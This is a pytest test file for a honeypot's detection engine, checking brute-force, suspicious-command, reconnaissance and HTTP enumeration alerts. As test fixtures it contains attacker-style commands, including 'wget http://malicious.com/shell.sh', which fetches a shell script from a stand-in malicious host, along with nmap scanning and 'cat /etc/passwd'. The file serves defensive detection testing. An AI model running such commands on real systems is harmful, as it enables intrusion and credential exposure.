"""Tests for detection engine."""

import pytest
from honeypot.detection import DetectionEngine
from honeypot.config import Config
from honeypot.session import SessionManager
from honeypot.database import Database
from honeypot.models import (
    Session,
    CommandRecord,
    HTTPRequest,
    EventType,
    Severity,
    Protocol,
)
from datetime import datetime, timezone


@pytest.fixture
async def setup_detection():
    """Setup detection engine with dependencies."""
    config = Config()
    config.detection.brute_force_threshold = 3
    config.detection.brute_force_window = 300

    db = Database(":memory:")
    await db.connect()

    session_manager = SessionManager(config)

    engine = DetectionEngine(config, session_manager, db)

    yield engine, session_manager, db

    await db.disconnect()


@pytest.mark.asyncio
async def test_detect_brute_force(setup_detection):
    """Test brute force detection."""
    engine, session_manager, db = setup_detection

    # Create session
    session = await session_manager.create_session(
        source_ip="192.168.1.100",
        source_port=54321,
        destination_port=2222,
        protocol=Protocol.SSH,
    )

    # Simulate multiple failed auth attempts
    from honeypot.models import AuthenticationAttempt, AuthenticationMethod, AuthenticationResult

    for i in range(5):
        attempt = AuthenticationAttempt(
            timestamp=datetime.now(timezone.utc),
            username="admin",
            method=AuthenticationMethod.PASSWORD,
            result=AuthenticationResult.FAILED,
            source_ip="192.168.1.100",
            session_id=session.session_id,
        )
        session.add_auth_attempt(attempt)
        await engine.record_auth_attempt("192.168.1.100")

    # Analyze session
    events = await engine.analyze_session(session)

    # Should detect brute force
    brute_force_events = [e for e in events if e.event_type == EventType.BRUTE_FORCE_DETECTED]
    assert len(brute_force_events) > 0


@pytest.mark.asyncio
async def test_detect_suspicious_commands(setup_detection):
    """Test detection of suspicious commands."""
    engine, session_manager, db = setup_detection

    # Create session
    session = await session_manager.create_session(
        source_ip="192.168.1.100",
        source_port=54321,
        destination_port=2222,
        protocol=Protocol.SSH,
    )

    # Add suspicious commands
    suspicious_commands = ["nmap -sV target", "wget http://malicious.com/shell.sh"]

    for cmd in suspicious_commands:
        command = CommandRecord(
            timestamp=datetime.now(timezone.utc),
            raw_command=cmd,
            parsed_command=cmd.split()[0],
            arguments=cmd.split()[1:],
            response="",
            exit_code=0,
            session_id=session.session_id,
        )
        session.add_command(command)

    # Analyze
    events = await engine.analyze_session(session)

    # Should detect suspicious commands
    suspicious_events = [e for e in events if e.event_type == EventType.SUSPICIOUS_COMMAND]
    assert len(suspicious_events) >= 2


@pytest.mark.asyncio
async def test_detect_reconnaissance(setup_detection):
    """Test detection of reconnaissance commands."""
    engine, session_manager, db = setup_detection

    # Create session
    session = await session_manager.create_session(
        source_ip="192.168.1.100",
        source_port=54321,
        destination_port=2222,
        protocol=Protocol.SSH,
    )

    # Add recon commands
    recon_commands = ["whoami", "id", "uname -a", "cat /etc/passwd"]

    for cmd in recon_commands:
        command = CommandRecord(
            timestamp=datetime.now(timezone.utc),
            raw_command=cmd,
            parsed_command=cmd.split()[0],
            arguments=cmd.split()[1:],
            response="output",
            exit_code=0,
            session_id=session.session_id,
        )
        session.add_command(command)

    # Analyze
    events = await engine.analyze_session(session)

    # Should detect reconnaissance
    recon_events = [e for e in events if e.event_type == EventType.RECONNAISSANCE]
    assert len(recon_events) >= 2


@pytest.mark.asyncio
async def test_detect_http_enumeration(setup_detection):
    """Test detection of HTTP directory enumeration."""
    engine, session_manager, db = setup_detection

    # Create session
    session = await session_manager.create_session(
        source_ip="192.168.1.100",
        source_port=54321,
        destination_port=8080,
        protocol=Protocol.HTTP,
    )

    # Add many unique HTTP requests (enumeration pattern)
    for i in range(30):
        request = HTTPRequest(
            timestamp=datetime.now(timezone.utc),
            method="GET",
            path=f"/page{i}",
            query_params={},
            headers={},
            user_agent="scanner",
            cookies={},
            body_size=0,
            status_code=404,
            source_ip="192.168.1.100",
            session_id=session.session_id,
            request_id=f"req-{i}",
        )
        session.add_http_request(request)

    # Analyze
    events = await engine.analyze_session(session)

    # Should detect enumeration
    enum_events = [e for e in events if e.event_type == EventType.ENUMERATION]
    assert len(enum_events) > 0


@pytest.mark.asyncio
async def test_no_detection_when_disabled():
    """Test that detection can be disabled."""
    config = Config()
    config.detection.enabled = False

    db = Database(":memory:")
    await db.connect()

    session_manager = SessionManager(config)
    engine = DetectionEngine(config, session_manager, db)

    # Create session with suspicious activity
    session = await session_manager.create_session(
        source_ip="192.168.1.100",
        source_port=54321,
        destination_port=2222,
        protocol=Protocol.SSH,
    )

    command = CommandRecord(
        timestamp=datetime.now(timezone.utc),
        raw_command="nmap target",
        parsed_command="nmap",
        arguments=["target"],
        response="",
        exit_code=0,
        session_id=session.session_id,
    )
    session.add_command(command)

    # Analyze
    events = await engine.analyze_session(session)

    # Should return no events when disabled
    assert len(events) == 0

    await db.disconnect()


@pytest.mark.asyncio
async def test_severity_levels(setup_detection):
    """Test that events have appropriate severity levels."""
    engine, session_manager, db = setup_detection

    # Create session
    session = await session_manager.create_session(
        source_ip="192.168.1.100",
        source_port=54321,
        destination_port=2222,
        protocol=Protocol.SSH,
    )

    # Brute force should be HIGH severity
    for i in range(5):
        await engine.record_auth_attempt("192.168.1.100")

    events = await engine.analyze_session(session)

    for event in events:
        if event.event_type == EventType.BRUTE_FORCE_DETECTED:
            assert event.severity == Severity.HIGH
